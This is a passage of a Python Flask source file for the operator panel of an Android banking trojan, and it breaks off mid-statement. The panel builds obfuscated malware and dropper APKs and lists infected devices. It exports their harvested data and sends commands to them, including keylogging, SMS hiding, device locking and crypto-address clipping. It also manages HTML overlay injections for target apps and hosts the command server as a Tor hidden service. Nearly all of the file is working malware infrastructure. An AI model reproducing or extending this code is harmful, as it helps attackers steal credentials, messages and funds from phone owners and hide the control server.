from collections import deque
from flask import Flask, request, render_template, send_file, redirect, url_for, session, abort, jsonify
from functools import wraps
from waitress import serve
from werkzeug.security import generate_password_hash, check_password_hash
import hmac
import json
import os
import re
import secrets
import shutil
import subprocess
import tempfile
import threading
import time
import urllib.error
import urllib.request
import uuid
import zipfile

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
app = Flask(
    __name__,
    static_folder=os.path.join(BASE_DIR, 'assets'),
    template_folder=os.path.join(BASE_DIR, 'templates'),
)
app.config['TEMPLATES_AUTO_RELOAD'] = True
app.config['MAX_CONTENT_LENGTH'] = 128 * 1024 * 1024  # 128 MiB upload cap
app.config['SESSION_COOKIE_HTTPONLY'] = True
app.config['SESSION_COOKIE_SAMESITE'] = 'Lax'


def _load_or_create_secret_key():
    env_key = os.environ.get('BUILDER_SECRET_KEY')
    if env_key:
        return env_key
    key_file = os.path.join(BASE_DIR, '.secret_key')
    if os.path.isfile(key_file):
        with open(key_file, 'r', encoding='utf-8') as f:
            stored = f.read().strip()
            if len(stored) >= 32:
                return stored
    generated = secrets.token_hex(32)
    with open(key_file, 'w', encoding='utf-8') as f:
        f.write(generated)
    return generated


app.secret_key = _load_or_create_secret_key()

CONFIG = {
    'APK_FOLDER': os.environ.get('APK_FOLDER', r'\\wsl.localhost\Ubuntu-24.04\home\apks\apklist'),
    'DROPPERAPK_FOLDER': os.environ.get('DROPPERAPK_FOLDER', r'\\wsl.localhost\Ubuntu-24.04\home\apks\dropperlist'),
    'LOCAL_APK_FOLDER': os.path.join(BASE_DIR, 'output', 'apklist'),
    'LOCAL_DROPPERAPK_FOLDER': os.path.join(BASE_DIR, 'output', 'dropperlist'),
    'WSL_HTML_DIR': r'\\wsl.localhost\Ubuntu-24.04\var\www\html',
    'JOB_TEMP_ROOT': os.path.join(BASE_DIR, 'jobs'),
    'USERS_FILE': os.path.join(BASE_DIR, 'users.txt'),
    'ADMINS_FILE': os.path.join(BASE_DIR, 'admins.txt'),
    'BUILD_TIMEOUT_SEC': 600,
    'STALE_JOB_MAX_AGE_SEC': 3600,
}

os.makedirs(CONFIG['JOB_TEMP_ROOT'], exist_ok=True)
os.makedirs(CONFIG['LOCAL_APK_FOLDER'], exist_ok=True)
os.makedirs(CONFIG['LOCAL_DROPPERAPK_FOLDER'], exist_ok=True)
for fpath in (CONFIG['USERS_FILE'], CONFIG['ADMINS_FILE']):
    if not os.path.exists(fpath):
        open(fpath, 'w', encoding='utf-8').close()

_WSL_EXEC_LOCK = threading.Lock()
_JOB_HISTORY_LOCK = threading.Lock()
_JOB_HISTORY = deque(maxlen=50)

# Strict validation patterns for Gradle/Android build inputs
_RE_PACKAGE = re.compile(r'^(?:[a-zA-Z][a-zA-Z0-9_]*(?:\.[a-zA-Z][a-zA-Z0-9_]*)+)?$')
_RE_PKG_SEGMENT = re.compile(r'^(?:[a-zA-Z][a-zA-Z0-9_]{0,63})?$')
_RE_LABEL = re.compile(r'^[A-Za-z0-9 _.\-]{0,64}$')
_RE_VERSION = re.compile(r'^(?:[0-9]{1,4}(?:\.[0-9]{1,4}){0,3})?$')
_RE_TOKEN = re.compile(r'^[A-Za-z0-9+/=_\-.:]{0,256}$')
_RE_SERVER = re.compile(r'^(?:https?://)?[A-Za-z0-9.\-:\[\]]{1,253}(?:/[A-Za-z0-9._~:/?#\[\]@!$&\'()*+,;=%\-]*)?$')
_RE_ETH_ADDR = re.compile(r'^(?:0x[a-fA-F0-9]{40})?$')
_RE_BTC_ADDR = re.compile(r'^(?:[13][a-km-zA-HJ-NP-Z1-9]{25,34}|bc1[ac-hj-np-z02-9]{11,71})?$')
_RE_USERNAME = re.compile(r'^[A-Za-z0-9_.\-]{1,64}$')
_BOOL_VALUES = frozenset({'', 'on', 'true', 'false', '1', '0'})
_APPCRT_VALUES = frozenset({'', '4333', '4340', '4350', '4360', '4370', '4380'})
_SDKMMM_VALUES = frozenset({'', '858822', '343534', '549539'})
_TRANSPORT_MODES = frozenset({'', 'normal', 'tor'})
_RE_HOST = re.compile(r'^[A-Za-z0-9.\-:\[\]]{0,253}$')
_RE_DIGITS = re.compile(r'^[0-9]{0,5}$')


def _flag_values(*extra):
    return frozenset(_BOOL_VALUES | set(extra))


_COMMON_OBF_FLAGS = {
    'obsufapk': _flag_values('47', '67'),
    'apkprotect': _flag_values('123'),
    'ch_DebugRemoval': _flag_values('10'),
    'ch_Goto': _flag_values('11'),
    'ch_LibEncryption': _flag_values('18'),
    'ch_CallIndirection': _flag_values('19'),
    'ch_AssetEncryption': _flag_values('13'),
    'ch_MethodOverload': _flag_values('20'),
    'ch_ResStringEncryption': _flag_values('21'),
    'ch_ArithmeticBranch': _flag_values('22'),
    'ch_Reflection': _flag_values('23'),
    'ch_Reorder': _flag_values('23', '24'),
    'ch_RandomManifest': _flag_values('17', '24'),
}

BUILD_PARAM_SCHEMA = {
    'ircserver': lambda v: v == '' or (_RE_SERVER.match(v) is not None and not any(c in v for c in ('$', '`', ';', '|', '&', '\n', '\r', '\\'))),
    'keybackend': _RE_TOKEN,
    'vector': _RE_TOKEN,
    'nameapp': _RE_LABEL,
    'accessibilityname': _RE_LABEL,
    'tag': _RE_LABEL,
    'versionapk': _RE_VERSION,
    'select': _RE_PACKAGE,
    'ethereumclip': _RE_ETH_ADDR,
    'bitcoinclip': _RE_BTC_ADDR,
    'chagnepackagezero': _RE_PKG_SEGMENT,
    'chagnepackagetwo': _RE_PKG_SEGMENT,
    'chagnepackageone': _RE_PKG_SEGMENT,
    'ignore_debug': _flag_values('3'),
    'ch_cis': _flag_values('4'),
    'securedropper': _flag_values('76'),
    'addwaitview': _flag_values('2'),
    'build_inj': _flag_values('1'),
    'package_xiaomi': _flag_values('66'),
    'changepackageapp': _flag_values('83'),
    'changaccessibilityfile': _flag_values('124539'),
    'apkprotecttwo': _flag_values('256'),
    'cryptapk': _flag_values('162'),
    'appcrt': _APPCRT_VALUES,
    'sdkmmm': _SDKMMM_VALUES,
    'transportmode': _TRANSPORT_MODES,
    'proxyhost': _RE_HOST,
    'proxyport': _RE_DIGITS,
    'heartbeatsec': _RE_DIGITS,
    'autosync': _flag_values(),
    'fallbackurls': lambda v: v == '' or all(_RE_SERVER.match(part.strip()) is not None and not any(c in part for c in ('$', '`', '|', '&', '\n', '\r', '\\')) for part in v.split(';') if part.strip()),
    **_COMMON_OBF_FLAGS,
}

DROPPER_PARAM_SCHEMA = {
    'nameappdrop': _RE_LABEL,
    'inccorp': _RE_LABEL,
    'packagenameapk': _RE_PACKAGE,
    **_COMMON_OBF_FLAGS,
}

_PHP_ARG_ALIASES = {
    'select': 'whitapp',
    'ch_DebugRemoval': 'DebugRemoval',
    'ch_Goto': 'Goto',
    'ch_LibEncryption': 'LibEncryption',
    'ch_CallIndirection': 'CallIndirection',
    'ch_AssetEncryption': 'AssetEncryption',
    'ch_MethodOverload': 'MethodOverload',
    'ch_ResStringEncryption': 'ResStringEncryption',
    'ch_ArithmeticBranch': 'ArithmeticBranch',
    'ch_Reflection': 'Reflection',
    'ch_Reorder': 'Reorder',
    'ch_RandomManifest': 'RandomManifest',
}


def validate_build_args(args, schema):
    """Validate and normalize query parameters against a strict allowlist schema."""
    validated = {}
    for key, raw_val in args.items():
        if key not in schema:
            abort(400, description=f"Unsupported build parameter: {key}")
        val = raw_val.strip()
        rule = schema[key]
        if isinstance(rule, frozenset):
            ok = val in rule
        elif isinstance(rule, re.Pattern):
            ok = rule.match(val) is not None
        elif callable(rule):
            ok = bool(rule(val))
        else:
            ok = False
        if not ok:
            abort(400, description=f"Invalid value for parameter: {key}")
        validated[key] = val
    return validated


def _cleanup_stale_jobs(max_age_sec=None):
    """Remove orphaned job and staging directories older than max_age_sec."""
    max_age = CONFIG['STALE_JOB_MAX_AGE_SEC'] if max_age_sec is None else max_age_sec
    now = time.time()
    root = CONFIG['JOB_TEMP_ROOT']
    if not os.path.isdir(root):
        return 0
    removed = 0
    for entry in os.listdir(root):
        if not entry.startswith(('job_', 'stage_')):
            continue
        full_path = os.path.join(root, entry)
        if not os.path.isdir(full_path):
            continue
        try:
            age = now - os.path.getmtime(full_path)
            if age > max_age:
                shutil.rmtree(full_path, ignore_errors=True)
                removed += 1
        except OSError:
            pass
    return removed


def load_credentials(filename):
    credentials = {}
    with open(filename, 'r', encoding='utf-8') as f:
        for line in f:
            line = line.strip()
            if ',' in line:
                username, password = line.split(',', 1)
                credentials[username] = password
    return credentials


def save_credentials(filename, credentials):
    with open(filename, 'w', encoding='utf-8') as f:
        for username, password in credentials.items():
            f.write(f"{username},{password}\n")


def _verify_password(stored_secret, candidate):
    if stored_secret.startswith(('pbkdf2:', 'scrypt:')):
        return check_password_hash(stored_secret, candidate)
    return hmac.compare_digest(stored_secret, candidate)


USERS = load_credentials(CONFIG['USERS_FILE'])
ADMINS = load_credentials(CONFIG['ADMINS_FILE'])


@app.after_request
def apply_security_headers(response):
    response.headers['X-Content-Type-Options'] = 'nosniff'
    response.headers['X-Frame-Options'] = 'SAMEORIGIN'
    response.headers['Referrer-Policy'] = 'no-referrer'
    return response


def login_required(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        if not session.get('logged_in'):
            return redirect(url_for('login'))
        return f(*args, **kwargs)
    return decorated


def admin_required(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        if not session.get('logged_in'):
            return redirect(url_for('login'))
        if not session.get('is_admin', False):
            abort(403, description="Administrator privileges required")
        return f(*args, **kwargs)
    return decorated


def _resolve_output_folder(primary_key, local_key):
    primary = CONFIG[primary_key]
    if os.path.isdir(primary):
        return primary
    return CONFIG[local_key]


def _list_apks(folder):
    if not os.path.isdir(folder):
        return []
    return sorted(f for f in os.listdir(folder) if f.endswith('.apk'))


def _get_session_staging_dir():
    """Return a per-session staging directory for uploaded assets."""
    job_token = session.get('staging_id')
    if not job_token or not re.fullmatch(r'[a-f0-9]{32}', job_token):
        job_token = uuid.uuid4().hex
        session['staging_id'] = job_token
    staging_dir = os.path.join(CONFIG['JOB_TEMP_ROOT'], f"stage_{job_token}")
    os.makedirs(staging_dir, exist_ok=True)
    return staging_dir


def _validate_and_save_upload(file_storage, dest_path, expected_kind):
    """Validate uploaded file extension, magic bytes, and structural integrity before saving."""
    if not file_storage or not file_storage.filename:
        return False
    filename = os.path.basename(file_storage.filename).lower()
    stream = file_storage.stream
    header = stream.read(16)
    stream.seek(0)

    if expected_kind == 'png':
        if not filename.endswith('.png') or header[:8] != b'\x89PNG\r\n\x1a\n':
            abort(400, description="Invalid PNG asset")
    elif expected_kind == 'apk':
        if not filename.endswith('.apk') or header[:4] != b'PK\x03\x04':
            abort(400, description="Invalid APK archive")
    elif expected_kind == 'html':
        if not filename.endswith(('.html', '.htm')) or b'\x00' in header:
            abort(400, description="Invalid HTML template")
    else:
        abort(400, description="Unsupported upload kind")

    file_storage.save(dest_path)

    if expected_kind == 'apk' and not zipfile.is_zipfile(dest_path):
        os.remove(dest_path)
        abort(400, description="Corrupted APK archive structure")
    if expected_kind == 'html':
        try:
            with open(dest_path, 'r', encoding='utf-8') as hf:
                hf.read(65536)
        except UnicodeDecodeError:
            os.remove(dest_path)
            abort(400, description="HTML template must be valid UTF-8")
    return True


def _record_job(job_id, script_name, mode, returncode, duration_sec):
    with _JOB_HISTORY_LOCK:
        _JOB_HISTORY.appendleft({
            'job_id': job_id,
            'script': script_name,
            'mode': mode,
            'returncode': returncode,
            'duration_sec': round(duration_sec, 3),
            'timestamp': int(time.time()),
        })


def _run_isolated_job(script_name, validated_args, staged_files):
    """Execute a build script inside an isolated per-job temporary directory."""
    _cleanup_stale_jobs()
    job_id = uuid.uuid4().hex
    started = time.monotonic()
    win_job_dir = tempfile.mkdtemp(prefix=f"job_{job_id}_", dir=CONFIG['JOB_TEMP_ROOT'])
    win_tmp_dir = os.path.join(win_job_dir, 'tmp')
    win_gradle_home = os.path.join(win_job_dir, 'gradle_home')
    os.makedirs(win_tmp_dir, exist_ok=True)
    os.makedirs(win_gradle_home, exist_ok=True)

    wsl_job_dir = f"/tmp/builder_jobs/{job_id}"
    wsl_tmp_dir = f"{wsl_job_dir}/tmp"
    wsl_gradle_home = f"{wsl_job_dir}/gradle_home"
    wsl_available = os.path.isdir(CONFIG['WSL_HTML_DIR'])
    cli_args = []
    for k, v in validated_args.items():
        cli_args.append(f"{k}={v}")
        alias = _PHP_ARG_ALIASES.get(k)
        if alias:
            cli_args.append(f"{alias}={v}")

    try:
        for src_path, target_name in staged_files:
            if os.path.isfile(src_path):
                shutil.copy2(src_path, os.path.join(win_job_dir, target_name))

        env = os.environ.copy()
        env['TMP'] = win_tmp_dir
        env['TEMP'] = win_tmp_dir
        env['BUILD_JOB_ID'] = job_id

        if wsl_available:
            with _WSL_EXEC_LOCK:
                for src_path, target_name in staged_files:
                    if os.path.isfile(src_path):
                        shutil.copy2(src_path, os.path.join(CONFIG['WSL_HTML_DIR'], target_name))

                subprocess.run(
                    [
                        'wsl', '-d', 'Ubuntu-24.04', '-u', 'root', '-e', 'sh', '-c',
                        (
                            f'mkdir -p {wsl_tmp_dir} {wsl_gradle_home}/caches/modules-2 && '
                            f'if [ -d /root/.gradle/wrapper ]; then ln -sfn /root/.gradle/wrapper {wsl_gradle_home}/wrapper; fi && '
                            f'if [ -d /root/.gradle/caches/modules-2/files-2.1 ]; then '
                            f'cp -al /root/.gradle/caches/modules-2/files-2.1 {wsl_gradle_home}/caches/modules-2/files-2.1 2>/dev/null || true; fi'
                        ),
                    ],
                    cwd=win_job_dir,
                    capture_output=True,
                    text=True,
                    timeout=30,
                )
                env['TMPDIR'] = wsl_tmp_dir
                env['GRADLE_USER_HOME'] = wsl_gradle_home
                env['BUILD_JOB_DIR'] = wsl_job_dir
                env['JAVA_TOOL_OPTIONS'] = f"-Djava.io.tmpdir={wsl_tmp_dir}"
                cmd = [
                    'wsl', '-d', 'Ubuntu-24.04', '-u', 'root',
                    '--cd', '/var/www/html', '--',
                    'env',
                    f'TMPDIR={wsl_tmp_dir}',
                    f'GRADLE_USER_HOME={wsl_gradle_home}',
                    f'BUILD_JOB_ID={job_id}',
                    f'BUILD_JOB_DIR={wsl_job_dir}',
                    f'JAVA_TOOL_OPTIONS=-Djava.io.tmpdir={wsl_tmp_dir}',
                    'php', f'/var/www/html/{script_name}',
                    *cli_args,
                ]
                res = subprocess.run(
                    cmd,
                    cwd=win_job_dir,
                    env=env,
                    capture_output=True,
                    text=True,
                    timeout=CONFIG['BUILD_TIMEOUT_SEC'],
                )
                mode = 'wsl'
        else:
            php_bin = shutil.which('php')
            local_script = os.path.join(BASE_DIR, script_name)
            if not php_bin or not os.path.isfile(local_script):
                with open(os.path.join(BASE_DIR, 'build.log'), 'a', encoding='utf-8') as lf:
                    lf.write(f"\n=== JOB {job_id} ({script_name}) skipped: WSL offline and local php unavailable ===\n")
                _record_job(job_id, script_name, 'unavailable', -1, time.monotonic() - started)
                return None
            env['TMPDIR'] = win_tmp_dir
            env['GRADLE_USER_HOME'] = win_gradle_home
            env['BUILD_JOB_DIR'] = win_job_dir
            env['JAVA_TOOL_OPTIONS'] = f"-Djava.io.tmpdir={win_tmp_dir}"
            cmd = [php_bin, local_script, *cli_args]
            res = subprocess.run(
                cmd,
                cwd=BASE_DIR,
                env=env,
                capture_output=True,
                text=True,
                timeout=CONFIG['BUILD_TIMEOUT_SEC'],
            )
            mode = 'local'

        with open(os.path.join(BASE_DIR, 'build.log'), 'a', encoding='utf-8') as lf:
            lf.write(f"\n=== JOB {job_id} ({script_name}, {mode}) rc={res.returncode} ===\n{res.stdout}\n{res.stderr}\n")
        _record_job(job_id, script_name, mode, res.returncode, time.monotonic() - started)
        return res
    finally:
        shutil.rmtree(win_job_dir, ignore_errors=True)
        if wsl_available:
            try:
                subprocess.run(
                    ['wsl', '-d', 'Ubuntu-24.04', '-u', 'root', '--', 'rm', '-rf', wsl_job_dir],
                    cwd=BASE_DIR,
                    capture_output=True,
                    text=True,
                    timeout=30,
                )
            except Exception:
                pass


def _endpoint_base_url():
    return os.environ.get('ENDPOINT_URL', 'http://127.0.0.1:8443').rstrip('/')


def _endpoint_request(path, method='GET', payload=None, timeout=5):
    url = f"{_endpoint_base_url()}{path}"
    data = json.dumps(payload).encode('utf-8') if payload is not None else None
    headers = {'Content-Type': 'application/json'} if data is not None else {}
    req = urllib.request.Request(url, data=data, headers=headers, method=method)
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        return resp.status, json.loads(resp.read().decode('utf-8'))


def _stop_endpoint_server():
    try:
        subprocess.run(
            ['wsl', '-d', 'Ubuntu-24.04', '-u', 'root', '--', 'pkill', '-f', 'endpoint_server.py'],
            cwd=BASE_DIR,
            capture_output=True,
            text=True,
            timeout=10,
        )
        time.sleep(0.4)
        return True
    except Exception:
        return False


def _ensure_endpoint_server():
    try:
        code, data = _endpoint_request('/health', timeout=1.5)
        if code == 200:
            return data
    except Exception:
        pass
    wsl_script = '/mnt/' + BASE_DIR[0].lower() + BASE_DIR[2:].replace('\\', '/') + '/endpoint_server.py'
    try:
        subprocess.Popen(
            ['wsl', '-d', 'Ubuntu-24.04', '-u', 'root', '--', 'python3', wsl_script],
            cwd=BASE_DIR,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            creationflags=getattr(subprocess, 'CREATE_NEW_PROCESS_GROUP', 0),
        )
        time.sleep(1.0)
        code, data = _endpoint_request('/health', timeout=2.0)
        if code == 200:
            return data
    except Exception:
        pass
    return None


@app.route('/health', methods=['GET'])
def health():
    ep_status = None
    try:
        _, ep_status = _endpoint_request('/health', timeout=1.0)
    except Exception:
        ep_status = None
    return jsonify({
        'status': 'ok',
        'wsl_mounted': os.path.isdir(CONFIG['WSL_HTML_DIR']),
        'local_php': bool(shutil.which('php')),
        'apk_count': len(_list_apks(_resolve_output_folder('APK_FOLDER', 'LOCAL_APK_FOLDER'))),
        'dropper_apk_count': len(_list_apks(_resolve_output_folder('DROPPERAPK_FOLDER', 'LOCAL_DROPPERAPK_FOLDER'))),
        'endpoint_server': bool(ep_status and ep_status.get('status') == 'ok'),
        'clients_total': ep_status.get('clients', 0) if ep_status else 0,
        'clients_online': ep_status.get('online', 0) if ep_status else 0,
        'endpoint_uptime_sec': ep_status.get('uptime_sec', 0) if ep_status else 0,
        'active_sockets': ep_status.get('active_sockets', 0) if ep_status else 0,
    })


@app.route('/jobs/status', methods=['GET'])
@login_required
def jobs_status():
    with _JOB_HISTORY_LOCK:
        return jsonify({'jobs': list(_JOB_HISTORY)})


@app.route('/clients', methods=['GET'])
@login_required
def clients_page():
    return render_template('clients.html')


@app.route('/endpoint', methods=['GET'])
@login_required
def endpoint_page():
    return render_template('endpoint.html')


@app.route('/injections', methods=['GET'])
@login_required
def injections_page():
    return render_template('injections.html')


@app.route('/logs', methods=['GET'])
@login_required
def logs_page():
    return render_template('logs.html')


@app.route('/artifacts', methods=['GET'])
@login_required
def artifacts_page():
    apks = _list_apks(_resolve_output_folder('APK_FOLDER', 'LOCAL_APK_FOLDER'))
    with _JOB_HISTORY_LOCK:
        jobs = list(_JOB_HISTORY)
    return render_template('artifacts.html', apk_files=apks, jobs=jobs)


@app.route('/api/clients', methods=['GET'])
@login_required
def api_clients_list():
    try:
        _, data = _endpoint_request('/api/clients', timeout=3.0)
        data['endpoint_online'] = True
        return jsonify(data)
    except Exception:
        state_file = os.path.join(BASE_DIR, 'clients_state.json')
        items = []
        if os.path.isfile(state_file):
            with open(state_file, 'r', encoding='utf-8') as sf:
                raw = json.load(sf)
            items = list(raw.values()) if isinstance(raw, dict) else []
        return jsonify({'clients': items, 'config': {'port': 8443}, 'endpoint_online': False})


@app.route('/api/clients/<uid>/data', methods=['GET'])
@login_required
def api_client_data(uid):
    if not re.fullmatch(r'[A-Za-z0-9._\-]{1,128}', uid):
        abort(400, description="Invalid client UID")
    try:
        code, data = _endpoint_request(f'/api/clients/{uid}/data', timeout=3.0)
        return jsonify(data), code
    except urllib.error.HTTPError as exc:
        return jsonify({'error': exc.reason}), exc.code
    except Exception:
        ds_file = os.path.join(BASE_DIR, 'client_data', uid, 'datasets.json')
        datasets = {}
        if os.path.isfile(ds_file):
            with open(ds_file, 'r', encoding='utf-8') as df:
                datasets = json.load(df)
        return jsonify({'client': {'uid': uid}, 'datasets': datasets, 'endpoint_online': False})


@app.route('/api/clients/<uid>/export', methods=['GET'])
@login_required
def api_client_export(uid):
    if not re.fullmatch(r'[A-Za-z0-9._\-]{1,128}', uid):
        abort(400, description="Invalid client UID")
    try:
        _, payload = _endpoint_request(f'/api/clients/{uid}/data', timeout=3.0)
        merged = {**payload.get('client', {}), **payload.get('datasets', {})}
    except Exception:
        merged = None
    if not merged:
        abort(404, description="Client not found")
    resp = jsonify(merged)
    resp.headers['Content-Disposition'] = f'attachment; filename="{uid}_telemetry.json"'
    return resp


@app.route('/api/clients/<uid>/artifact/<filename>', methods=['GET'])
@login_required
def api_client_artifact(uid, filename):
    if not re.fullmatch(r'[A-Za-z0-9._\-]{1,128}', uid):
        abort(400, description="Invalid client UID")
    client_dir = os.path.join(BASE_DIR, 'client_data', uid)
    return send_file(_safe_apk_path(client_dir, filename), as_attachment=False)


@app.route('/api/clients/<uid>/command', methods=['POST'])
@login_required
def api_client_command(uid):
    if not re.fullmatch(r'[A-Za-z0-9._\-]{1,128}', uid):
        abort(400, description="Invalid client UID")
    body = request.get_json(silent=True) or {}
    cmd_name = str(body.get('command', '')).strip()
    payload_obj = body.get('payload') or {}
    if not re.fullmatch(r'[a-zA-Z0-9_]{1,64}', cmd_name) or not isinstance(payload_obj, dict):
        abort(400, description="Invalid command or payload")
    try:
        code, data = _endpoint_request(f'/api/clients/{uid}/command', method='POST', payload={
            'command': cmd_name,
            'payload': payload_obj,
        })
        return jsonify(data), code
    except urllib.error.HTTPError as exc:
        return jsonify({'error': exc.reason}), exc.code
    except Exception as exc:
        return jsonify({'error': f'Endpoint unreachable: {exc}'}), 503


@app.route('/api/clients/<uid>/delete', methods=['POST'])
@login_required
def api_client_delete(uid):
    if not re.fullmatch(r'[A-Za-z0-9._\-]{1,128}', uid):
        abort(400, description="Invalid client UID")
    try:
        code, data = _endpoint_request(f'/api/clients/{uid}/delete', method='POST', payload={})
        return jsonify(data), code
    except urllib.error.HTTPError as exc:
        return jsonify({'error': exc.reason}), exc.code
    except Exception as exc:
        return jsonify({'error': f'Endpoint unreachable: {exc}'}), 503


@app.route('/api/endpoint/logs', methods=['GET'])
@login_required
def api_endpoint_logs():
    try:
        _, data = _endpoint_request('/api/logs', timeout=2.0)
        return jsonify(data)
    except Exception:
        log_file = os.path.join(BASE_DIR, 'test_server.log')
        lines = []
        if os.path.isfile(log_file):
            with open(log_file, 'r', encoding='utf-8', errors='replace') as lf:
                lines = [ln.rstrip('\n') for ln in lf.readlines()[-120:]]
        return jsonify({'lines': lines})


@app.route('/api/endpoint/control', methods=['POST'])
@login_required
def api_endpoint_control():
    body = request.get_json(silent=True) or {}
    action = str(body.get('action', '')).strip()
    if action == 'start':
        status = _ensure_endpoint_server()
        return jsonify({'ok': bool(status), 'status': status}), (200 if status else 503)
    if action == 'stop':
        _stop_endpoint_server()
        return jsonify({'ok': True, 'stopped': True})
    if action == 'restart':
        _stop_endpoint_server()
        status = _ensure_endpoint_server()
        return jsonify({'ok': bool(status), 'status': status}), (200 if status else 503)
    if action == 'clear_logs':
        try:
            code, data = _endpoint_request('/api/logs/clear', method='POST', payload={})
            return jsonify(data), code
        except Exception:
            with open(os.path.join(BASE_DIR, 'test_server.log'), 'w', encoding='utf-8') as lf:
                lf.write('')
            return jsonify({'ok': True})
    if action == 'clear_offline':
        try:
            code, data = _endpoint_request('/api/clients/clear_offline', method='POST', payload={})
            return jsonify(data), code
        except Exception as exc:
            return jsonify({'error': f'Endpoint unreachable: {exc}'}), 503
    if action == 'broadcast':
        cmd_name = str(body.get('command', '')).strip()
        payload_obj = body.get('payload') or {}
        online_only = bool(body.get('online_only', True))
        if not re.fullmatch(r'[a-zA-Z0-9_]{1,64}', cmd_name) or not isinstance(payload_obj, dict):
            abort(400, description="Invalid broadcast command or payload")
        try:
            code, data = _endpoint_request('/api/broadcast', method='POST', payload={
                'command': cmd_name,
                'payload': payload_obj,
                'online_only': online_only,
            })
            return jsonify(data), code
        except Exception as exc:
            return jsonify({'error': f'Endpoint unreachable: {exc}'}), 503
    abort(400, description="Unsupported control action")


@app.route('/api/injections', methods=['GET', 'POST'])
@login_required
def api_injections():
    if request.method == 'GET':
        try:
            _, data = _endpoint_request('/api/injections', timeout=3.0)
            return jsonify(data)
        except Exception as exc:
            return jsonify({'injections': [], 'error': str(exc)})
    body = request.get_json(silent=True) or {}
    pkg = str(body.get('inject', '')).strip()
    html = str(body.get('html', ''))
    if not _RE_PACKAGE.match(pkg) or not pkg or not html:
        abort(400, description="Valid target package and HTML payload required")
    try:
        code, data = _endpoint_request('/api/injections', method='POST', payload=body)
        return jsonify(data), code
    except Exception as exc:
        return jsonify({'error': f'Endpoint unreachable: {exc}'}), 503


@app.route('/api/injections/<pkg>/delete', methods=['POST'])
@login_required
def api_injection_delete(pkg):
    if not _RE_PACKAGE.match(pkg) or not pkg:
        abort(400, description="Invalid package name")
    try:
        code, data = _endpoint_request(f'/api/injections/{pkg}/delete', method='POST', payload={})
        return jsonify(data), code
    except Exception as exc:
        return jsonify({'error': f'Endpoint unreachable: {exc}'}), 503


@app.route('/api/endpoint/config', methods=['POST'])
@admin_required
def api_endpoint_config():
    body = request.get_json(silent=True) or {}
    aes_key = str(body.get('aes_key', '')).strip()
    aes_iv = str(body.get('aes_iv', '')).strip()
    if len(aes_key.encode('utf-8')) not in (16, 24, 32) or len(aes_iv.encode('utf-8')) != 16:
        abort(400, description="AES key must be 16/24/32 bytes and IV must be 16 bytes")
    eth = str(body.get('clipperEth', '')).strip()
    btc = str(body.get('clipperBtc', '')).strip()
    if eth and not _RE_ETH_ADDR.match(eth):
        abort(400, description="Invalid ETH clipper address")
    if btc and not _RE_BTC_ADDR.match(btc):
        abort(400, description="Invalid BTC clipper address")
    payload = {'aes_key': aes_key, 'aes_iv': aes_iv}
    for field in ('policy_push', 'lockDevice', 'offSound', 'keylogger', 'hideSMS', 'clearPush', 'readPush', 'clipperEth', 'clipperBtc', 'clipperEnabled', 'transportMode', 'proxyHost', 'proxyPort', 'heartbeatSec', 'autoSync', 'arrayUrl'):
        if field in body:
            payload[field] = body[field]
    try:
        code, data = _endpoint_request('/api/config', method='POST', payload=payload)
        return jsonify(data), code
    except Exception as exc:
        return jsonify({'error': f'Endpoint unreachable: {exc}'}), 503


def _tor_status():
    cmd = (
        "if [ -s /var/lib/mirage-tor/tor.pid ] && kill -0 \"$(cat /var/lib/mirage-tor/tor.pid)\" 2>/dev/null; "
        "then echo RUNNING; else echo STOPPED; fi; "
        "cat /var/lib/mirage-tor/hs/hostname 2>/dev/null || true"
    )
    try:
        res = subprocess.run(
            ['wsl', '-d', 'Ubuntu-24.04', '-u', 'root', '-e', 'bash', '-c', cmd],
            cwd=BASE_DIR,
            capture_output=True,
            text=True,
            timeout=10,
        )
        lines = [ln.strip() for ln in (res.stdout or '').splitlines() if ln.strip()]
        running = bool(lines and lines[0] == 'RUNNING')
        onion = lines[1] if len(lines) > 1 and lines[1].endswith('.onion') else ''
        return {
            'available': os.path.isdir(CONFIG['WSL_HTML_DIR']),
            'running': running,
            'socks_port': 9050,
            'hidden_port': 80,
            'target_port': 8443,
            'onion_hostname': onion,
            'onion_url': f'http://{onion}:80' if onion else '',
        }
    except Exception as exc:
        return {'available': False, 'running': False, 'error': str(exc), 'onion_hostname': '', 'onion_url': ''}


@app.route('/api/endpoint/tor', methods=['GET', 'POST'])
@login_required
def api_endpoint_tor():
    if request.method == 'GET':
        return jsonify(_tor_status())
    if not session.get('is_admin'):
        abort(403, description="Administrator privileges required")
    body = request.get_json(silent=True) or {}
    action = str(body.get('action', '')).strip()
    if action not in ('start', 'stop', 'new_identity'):
        abort(400, description="Invalid Tor action")
    if action == 'stop':
        subprocess.run(
            [
                'wsl', '-d', 'Ubuntu-24.04', '-u', 'root', '-e', 'bash', '-c',
                "if [ -s /var/lib/mirage-tor/tor.pid ]; then kill \"$(cat /var/lib/mirage-tor/tor.pid)\" 2>/dev/null || true; rm -f /var/lib/mirage-tor/tor.pid; fi",
            ],
            cwd=BASE_DIR,
            capture_output=True,
            text=True,
            timeout=10,
        )
        time.sleep(0.3)
        return jsonify({'ok': True, **_tor_status()})

    rotate_clause = "rm -rf /var/lib/mirage-tor/hs/* && " if action == 'new_identity' else ""
    tor_cmd = (
        "command -v tor >/dev/null 2>&1 || (apt-get update && DEBIAN_FRONTEND=noninteractive apt-get install -y tor); "
        "if [ -s /var/lib/mirage-tor/tor.pid ]; then kill \"$(cat /var/lib/mirage-tor/tor.pid)\" 2>/dev/null || true; rm -f /var/lib/mirage-tor/tor.pid; sleep 0.2; fi; "
        f"mkdir -p /etc/tor /var/lib/mirage-tor/data /var/lib/mirage-tor/hs && {rotate_clause}"
        "chmod 700 /var/lib/mirage-tor /var/lib/mirage-tor/data /var/lib/mirage-tor/hs && "
        "SOCKS_LINE='SocksPort 127.0.0.1:9050'; "
        "if ss -lnt 2>/dev/null | grep -q '127\\.0\\.0\\.1:9050\\b'; then SOCKS_LINE='SocksPort 0'; fi; "
        "printf '%s\\nPidFile /var/lib/mirage-tor/tor.pid\\nDataDirectory /var/lib/mirage-tor/data\\nHiddenServiceDir /var/lib/mirage-tor/hs\\nHiddenServicePort 80 127.0.0.1:8443\\n' \"$SOCKS_LINE\" > /etc/tor/mirage_torrc && "
        "tor -f /etc/tor/mirage_torrc --RunAsDaemon 1 && "
